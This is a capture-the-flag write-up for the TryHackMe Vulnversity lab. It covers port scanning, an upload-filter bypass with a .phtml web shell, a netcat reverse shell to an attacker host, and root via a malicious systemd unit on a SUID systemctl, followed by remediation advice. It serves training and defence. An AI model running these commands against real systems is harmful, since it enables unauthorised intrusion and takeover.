# Vulnversity — TryHackMe

**Category:** Web Upload / Linux Privesc | **Difficulty:** Easy | **Type:** CTF Challenge

---

## 1. Executive Summary

Vulnversity is a full-cycle enumeration-to-root exercise: broad port scanning, directory brute forcing to find an upload portal, extension-filter bypass to achieve RCE via web shell, and SUID-binary privilege escalation to root.

**Overall risk: High** — unrestricted upload chained to a SUID misconfiguration.

## 2. Scope & Methodology
- Full-range port scan and service versioning
- Content discovery (`gobuster`)
- Upload filter bypass
- Reverse shell stabilization, local enumeration, SUID privesc

## 3. Technical Walkthrough

### Recon
```bash
nmap -sV -p- -T4 <TARGET_IP>
```
Notable ports typically include 21, 22, 139/445, 3333 (custom upload service), 3128 (Squid proxy).

### Content Discovery
```bash
gobuster dir -u http://<TARGET_IP>:3333 -w /usr/share/wordlists/dirb/common.txt
```
Locates `/internal/` hosting a file upload form.

### Exploitation
The upload form blocks `.php` by extension. Bypass with an alternate PHP-handled extension:
```bash
cp shell.php shell.phtml
```
Upload, then trigger:
```bash
curl "http://<TARGET_IP>:3333/internal/uploads/shell.phtml?cmd=id"
```

Reverse shell:
```bash
curl "http://<TARGET_IP>:3333/internal/uploads/shell.phtml?cmd=nc+-e+/bin/bash+<ATTACKER_IP>+4444"
nc -lvnp 4444
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
Locate user flag:
```bash
find / -iname "user.txt" 2>/dev/null
```

### Privilege Escalation
```bash
find / -perm -4000 2>/dev/null
```
`systemctl` (or a similarly privileged SUID binary in this build) is present. Cross-reference GTFOBins for the SUID escalation technique specific to the discovered binary — e.g. for `systemctl`:
```bash
TF=$(mktemp).service
cat <<EOF > $TF
[Service]
Type=oneshot
ExecStart=/bin/sh -c "chmod +s /bin/bash"
[Install]
WantedBy=multi-user.target
EOF
systemctl link $TF
systemctl enable --now $TF
/bin/bash -p
```
```bash
cat /root/root.txt
```

## 4. Findings

| # | Finding | Severity | CVSS 3.1 |
|---|---|---|---|
| F1 | Unrestricted/weakly-filtered file upload | Critical | 9.8 |
| F2 | Uploaded files executable from web-accessible path | High | 8.6 |
| F3 | SUID system-management binary enabling privesc | Critical | 8.4 |

## 5. Remediation
1. Content-type/magic-byte validation for uploads, not extension blocklisting.
2. Serve uploaded content from a non-executable location/mount, or strip execute permissions on write.
3. Remove SUID bits from system-management tooling (`systemctl` and similar) — these should never run with the setuid bit for interactive users.

## 6. Skills Demonstrated
Extended-range port scanning discipline, content discovery on non-standard ports, upload bypass technique application, GTFOBins-driven SUID privesc.
